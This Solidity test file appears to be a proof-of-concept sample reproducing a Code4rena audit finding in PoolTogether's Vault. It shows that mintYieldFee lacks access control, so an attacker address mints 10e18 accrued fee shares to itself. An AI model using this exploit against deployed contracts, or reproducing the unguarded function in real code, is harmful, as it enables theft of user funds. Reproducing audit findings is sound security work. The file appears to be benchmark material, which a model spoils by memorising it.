// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-07-pooltogether__H4
// Bug: Vault.mintYieldFee is external with no access control, allowing anyone to mint accrued yield fee shares to any recipient.
// Test: Accrues yield fee via liquidate(), then an unauthorized attacker calls mintYieldFee() and mints 10e18 vault shares to themselves.
pragma solidity ^0.8.17;

import "forge-std/Vm.sol";
import "../../contracts/code4rena/2023-07-pooltogether/H4_Vault.sol";

contract MockERC20 is ERC20 {
    constructor(string memory name_, string memory symbol_) ERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract MockTwabController {
    mapping(address => mapping(address => uint256)) internal _balances;
    mapping(address => uint256) internal _totalSupply;

    function balanceOf(address vault, address user) external view returns (uint256) {
        return _balances[vault][user];
    }

    function totalSupply(address vault) external view returns (uint256) {
        return _totalSupply[vault];
    }

    function mint(address to, uint96 amount) external {
        _balances[msg.sender][to] += amount;
        _totalSupply[msg.sender] += amount;
    }

    function burn(address from, uint96 amount) external {
        _balances[msg.sender][from] -= amount;
        _totalSupply[msg.sender] -= amount;
    }
}

contract MockYieldVault {
    mapping(address => uint256) public maxWithdrawAmount;

    function setMaxWithdraw(address account, uint256 amount) external {
        maxWithdrawAmount[account] = amount;
    }

    function maxWithdraw(address account) external view returns (uint256) {
        return maxWithdrawAmount[account];
    }

    function deposit(uint256 assets, address receiver) external returns (uint256) {
        maxWithdrawAmount[receiver] += assets;
        return assets;
    }
}

contract MockPrizePool {
    address public prizeToken;

    constructor(address prizeToken_) {
        prizeToken = prizeToken_;
    }

    function contributePrizeTokens(address, uint256 _amount) external pure returns (uint256) {
        return _amount;
    }
}

contract Vault_poc {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function assertEq(uint256 a, uint256 b) internal pure {
        require(a == b, "assertEq failed");
    }
    MockERC20 asset;
    MockERC20 prizeToken;
    MockTwabController twabController;
    MockYieldVault yieldVault;
    MockPrizePool prizePool;
    Vault vault;

    address feeRecipient = address(0xFEE);
    address liquidationPair = address(0x1100);
    address attacker = address(0xBAD);

    function setUp() public {
        asset = new MockERC20("Asset", "AST");
        prizeToken = new MockERC20("Prize", "PRZ");
        twabController = new MockTwabController();
        yieldVault = new MockYieldVault();
        prizePool = new MockPrizePool(address(prizeToken));

        // 10% yield fee (1e8 / 1e9)
        vault = new Vault(
            IERC20(address(asset)),
            "Vault Share",
            "vAST",
            TwabController(address(twabController)),
            IERC4626(address(yieldVault)),
            PrizePool(address(prizePool)),
            address(this),
            feeRecipient,
            1e8,
            address(this)
        );

        vault.setLiquidationPair(LiquidationPair(liquidationPair));
    }

    function test_mintYieldFee_anyoneCanMintToArbitraryRecipient() public {
        // Simulate 100e18 yield accrued in the yieldVault for the Vault
        yieldVault.setMaxWithdraw(address(vault), 100e18);

        // Liquidate 90e18, which accrues 10e18 to _yieldFeeTotalSupply
        vm.prank(liquidationPair);
        vault.liquidate(address(this), address(prizeToken), 1e18, address(vault), 90e18);

        assertEq(vault.yieldFeeTotalSupply(), 10e18);
        assertEq(vault.balanceOf(attacker), 0);
        assertEq(vault.balanceOf(feeRecipient), 0);

        // Unauthorized attacker calls mintYieldFee and steals all 10e18 yield fee shares
        vm.prank(attacker);
        vault.mintYieldFee(10e18, attacker);

        assertEq(vault.balanceOf(attacker), 10e18);
        assertEq(vault.balanceOf(feeRecipient), 0);
        assertEq(vault.yieldFeeTotalSupply(), 0);
    }
}
